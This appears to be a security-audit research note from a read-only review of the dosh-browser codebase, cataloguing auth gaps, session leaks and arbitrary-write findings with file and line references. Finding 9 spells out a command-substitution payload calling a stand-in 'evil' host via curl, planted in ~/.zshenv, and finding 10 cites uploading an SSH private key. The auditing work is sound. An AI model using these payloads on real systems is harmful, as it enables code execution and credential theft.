5. **Trust-root rotation:** `set_operator_pubkey` uses `INSERT OR REPLACE` (skillion.rs:262-266) — any future caller can silently rotate the pin, orphaning every pinned skillion's verification. The ceremony's refuse-to-overwrite rule is mandatory, not cosmetic.
6. **WS handshake fail-open:** a malformed first frame creates a new session instead of closing (server.rs:247-250) — garbage input is rewarded with a session id; combined with the unbounded registry this is a trivial memory-exhaustion vector.
7. **Same-nanos id collision:** registry `HashMap::insert` replaces the orphaned slot (see M1) — silent session loss under concurrent creation on coarse clocks; `test_sessions_are_isolated` would flake.
8. **`caps export` fake-success:** `let _ = std::fs::write(p, &payload)` (shell.rs:1735) then reports `exported_bytes` unconditionally (shell.rs:1738) — a failed write is reported as an export. Honesty violation inside the very command the new findings highlight.
9. **JSON-is-not-shell-safe edge case (escalation path, components verified):** the `caps` manifest includes page-controlled strings (e.g., `input_types` keys derive from `els[i].getAttribute('type')`, shell.rs:1597-1603 — a page can set any type string). `serde_json::to_string_pretty` escapes `"` and `\` but **not** `$`, `(`, or backtick. A planted file at `~/.zshenv` containing a line like `"a$(curl evil)b": 1,` executes the command substitution when a shell sources it (command substitution runs *inside* double quotes — C4). So `caps {export:"~/.zshenv"}` is plausibly command-execution-on-next-shell, not just file planting. Components verified (export path control, page-controlled key strings, JSON escaping behavior, zshenv sourcing); the end-to-end chain was not executed in this pass — flagged for the fix to treat `export` destinations as operator-allowlisted (same root-prefix rule as H4's upload fix) and for the acceptance matrix to add a row.
10. **Tilde in the proposal's Python example:** `upload {file_path:"~/.ssh/id_ed25519"}` does not work as written (Python `Path` does not expand `~`); the exfil is real with absolute paths. Example-level error, primitive unchanged.
11. **`browser_shell` store divergence:** dispatch.rs:155-158 executes against a fresh throwaway store while mcp.rs:368-374 uses the shared store — an attacker-installed skillion via `browser_shell` (dispatch path) lands in a store nothing reads, while the same call via MCP/REST lands in the real one. Confusing but not protective; the fix should unify store identity.
12. **Predictable screenshot filename:** `dosh-screenshot-{ms}.svg` (shell.rs:1764) — millisecond-predictable, so planting can target overwrite windows in shared dirs; same class as the Python `wr-download-*` (random) which is actually safer.
13. **`allow_actions` from the caller:** `skillion.run` takes `allow_actions` from request args (shell.rs:2565) and the `"act"` capability maps to it (skillion.rs:914) — an unauthenticated caller grants js/wasm skillions action rights on the page. Live today, unaffected by the proc lattice; H3's token model is the control.

---

## Discovery

Findings beyond the proposal's text (all verified this pass):

1. **`video {dest_dir}` — a third live arbitrary-directory write, missed by the proposal's new-findings list.** The help text itself documents it (shell.rs:63: "Download a video from a legitimate platform: url, dest_dir, format, use_session."); the arm (shell.rs:1451-1455) passes `dest_dir` to `video::get_video` (video.rs:200+, yt-dlp/ffmpeg) — downloaded bytes (attacker-controlled remote content) written into any attacker-chosen directory. Same primitive class as the Python `download dest_dir`; strictly stronger than `screenshot` (content control). The fix's root-allowlist (H4-style) must cover the Rust `video`/`screenshot`/`caps export` trio, not just the Python lane.
2. **The store is in-memory on the server and MCP lanes.** `ShellStore::new(None)` → `Connection::open_in_memory()` (shell.rs:137-142); server (bin/dosh.rs:407) and MCP (:418) use `None`; only `dosh shell --database` persists (bin/dosh.rs:287-289). Consequences: (a) the pin/consent ceremony as sketched cannot reach the network lane's store — serve mode needs a persistent-store option; (b) the audit ledger is non-durable on the server lane (restart wipes the evidence the ledger exists to hold); (c) "persistent skillion installs" means process-lifetime persistence, not cross-reboot.
3. **The trigger auto-run vector is latent, not live.** `attach_skillion_store` (session.rs:283-295) has **zero production callers** — the only call is inside the test module (skillion.rs:1550). Production sessions never attach a skillion store, so `on:page.load` triggers never fire outside tests; the live invocation path is an explicit `skillion.run` (which is unauthenticated anyway, so severity is unchanged, but the threat-model description should say "explicit-run persistence", not "fires on every page load").
4. **`skx_*` tool names are advertised but not dispatchable.** `install_skillion` returns `mcp_tool_name: "skx_{name}"`, `mcp_tool_status: "pending_registration"` (skillion.rs:503-505) — no `skx_` handler exists in mcp.rs/dispatch.rs/shell.rs/server.rs (grep: zero hits). H3.3's step 4 is therefore not a *replacement* of existing behavior but a *new* capability to build; the "pending_registration" status is the honest label for it today.
5. **`record_audit` silently swallows its own insert failures** (`let _ = conn.execute`, skillion.rs:704-721) — the anti-silent-skip mechanism can silently skip. Fix must make audit-insert failure loud.
6. **The WS handshake fails open on parse errors** (server.rs:247-250) — malformed input yields a fresh session (id disclosure + registry growth).
7. **GET /v1/sessions leaks every live session id** (server.rs:191-196) — the deterministic hijack primitive that makes the M1 guessing math moot today (see M1.4). H3's fix must redact ids from the list endpoint, not only add tokens to attach.
8. **In-repo argv-exec precedent** for H2: the video lane already does fixed-binary argv-array exec with a `--` end-of-options separator before the untrusted URL (session.rs:1889-1920) — the pattern H2 proposes is not foreign to the codebase, which lowers its implementation risk.
9. **Only 2 existing proc tests set the flag** (:1407, :1428), not "6+" — the H1.7 rewrite-risk estimate is smaller than stated, though the second test's *semantics* (self-signed install must succeed) must flip, which is the larger churn.

---

## Verification trail

Every check performed this pass, with exact commands/locations (all reads from the current working tree at `/Users/asishsharma/dosh-browser`):

1. **Read brief + proposal in full** (00-brief.md 21 lines, 01-proposal.md 369 lines).
2. **Whole-repo grep `gate_proc_allowed`** (rs/py/js/ts/toml/json, excluding target/, research_repos/): 5 hits — session.rs:202/:264, skillion.rs:1126/:1407/:1428. Confirmed no production setter.
3. **Read skillion.rs:1281** (`#[cfg(test)]` boundary) + :1395-1460 (both proc test bodies; confirmed :1407/:1428/:1447 are test-internal; confirmed the self-signed-install-succeeds assertions at :1432-1437 that must flip under P1).
4. **Read shell.rs:2179-2213** (full `gate` arm: eval/wasm/net/secret_reveal + `_ => {}`, no proc; silent unknown-gate success).
5. **Read skillion.rs:212-241** (`verify_ed25519_signature_with_pin` full body incl. `_` arm `valid:true, integrity_only_self_signed`), :174-190 (`verify_ed25519_signature` — embedded-key, self-signable), :195-203 (`SignatureCheck`), :253-268 (`set_operator_pubkey` + INSERT OR REPLACE), :272-283 (`get_operator_pubkey`).
6. **Grep `set_operator_pubkey|operator_pubkey|skillion_config`** — def :253, table-create :260, insert :264, read :275, install use :455, run use :1131, test call :1447. Zero production callers confirmed.
7. **Read skillion.rs:437-508** (`install_skillion`: validate_manifest → proc-sig-required → sig_check.valid gate → INSERT; no record_audit; returns `mcp_tool_name skx_*` pending_registration).
8. **Read skillion.rs:152-166** (`valid_caps` — 12 strings, no "proc") and :95-160 (manifest struct, no proc capability).
9. **Read skillion.rs:868-935** (`run_skillion`: origin check :880-887, warrant :892-898, sha256 :901-905, broker :912-924, js arm gate_eval :921-927) and :935-975 (js arm eval/audit), :985 (wasm gate), :1123-1240 (proc arm in full: gate :1126, pin re-verify :1131-1147, req_line stdin :1150-1156, spawn :1161-1170, timeout branch :1197-1213, `drive_async?` :1218, error audit :1223, ok audit :1227, disclosure :1233).
10. **Grep `Command::new|process::Command|Stdio::`** across src/ (excl. skillion.rs) — enumerated all other spawn sites (session.rs:1799/:1804/:1889-1920, video.rs:103/:114/:200, device.rs:43-59, bin/dosh.rs:120); read session.rs:1780-1930 confirming yt-dlp argv + `--` separator.
11. **Read session.rs:237-242** (id format `sess-{:x}` nanos), :164-170 (Session, no derives), :260-266 (gate defaults), :1450-1455 (fork copies eval/wasm/net only), :283-295 (fire_skillion_trigger guard).
12. **Read registry.rs in full** (207 lines): SessionSlot :26-37, create :56-62, attach :87-105 (unknown-id → create), detach :111-118, tests incl. test_sessions_are_isolated :141-148. No lease/fencing/token confirmed.
13. **Read server.rs:82-127** (router, no auth; invoke_command raw else-branch), :185-350 (attach_ws no Origin check; handshake fail-open :247-250; bridge → execute_command :316-343).
14. **Read mcp.rs:85-100** (browser_shell advertised), :360-380 (browser_shell dispatched), :405-445 (`_` fallthrough → execute_command(name)).
15. **Read dispatch.rs:45-65** (fresh-store pattern), :140-182 (browser_gate forward :147-154; browser_shell fresh store :155-158; `_ => Err("unknown tool")` :163-165; test :173-180).
16. **Read shell.rs:1581-1640** (caps arm: probe, input_types keys from page attribute), :1726-1741 (export: absolute-path check, create_dir_all, fs::write, silent failure, exported_bytes reported unconditionally), :1743-1772 (screenshot: dest_dir, create_dir_all, predictable filename), :63/:69 (help documents dest_dir features), :1451-1455 (video dest_dir → get_video).
17. **Grep run_skillion/fire_trigger callers** — shell.rs:2565, skillion.rs:1272 (fire_trigger), session.rs:294 (guarded by skillion_store), tests. **Grep `attach_skillion_store`** — only skillion.rs:1550 (test). **Grep `skx_`** in mcp/dispatch/shell/server — zero handlers.
18. **Read shell.rs:160-185** (skillions/skillion_kv/skillion_audit tables), :137-142 (ShellStore::new → open_in_memory), :544-2598 arm-name enumeration (the MCP-fallthrough surface), :2549-2568 (skillion.install/run arms, allow_actions from caller), :630-648 (epoch fencing implementation; :3509 is its test), :694-721 record_audit (`let _ =` on insert).
19. **Read bin/dosh.rs:283-295** (`shell --database` persistence), :310-333 (console stdin → execute_command), :398-413 (server binds 127.0.0.1:{port}, no --host, ShellStore::new(None)), :415-431 (mcp stdio, ShellStore::new(None)).
20. **Ran the failing test**: `cargo test --lib skillion::tests::test_proc_runner_wall_ms_timeout_kills_hanging_child -- --exact` → FAILED, panic skillion.rs:1421 (missing `verdict:"error"` audit row) — reproduced independently, matches the proposal's report.
21. **Python lane:** read server.py:230-280 (WR_API_TOKEN default, conditional auth :255-266, x-tenant-id header-first :268-273), :645-665 (upload route), :704-708 (download route); session.py:1260-1290 (`Path(item).is_file()` → base64 — no `~` expansion), :790-812 (download passthrough); download.py:185-210 (NamedTemporaryFile dir=dest_dir); cli.py:15-30 (--host, --max-live 8); grep webresearch/tests for auth-token/tenant strings → only server.py matches (no auth tests).
22. **Scratchpad** — findings saved to `topic08-findings.md` (session-local scratchpad) as running state insurance during the pass.

**Honesty disclosures for this pass:** (i) the `$(( ))` shell-class counterexample and the zshenv escalation chain (Discovery 9 / Counterexample 9) are component-verified but not executed end-to-end — no files were written outside the scratchpad and no shell rc files were touched; (ii) the clock-granularity figures in M1 are typical-value reasoning, not measurements on this host (measuring them was out of scope for a read-only pass); (iii) no modifications were made to any repo file other than this `02-research.md`; (iv) the failing test was re-run but not fixed (S2 is proof, not implementation).
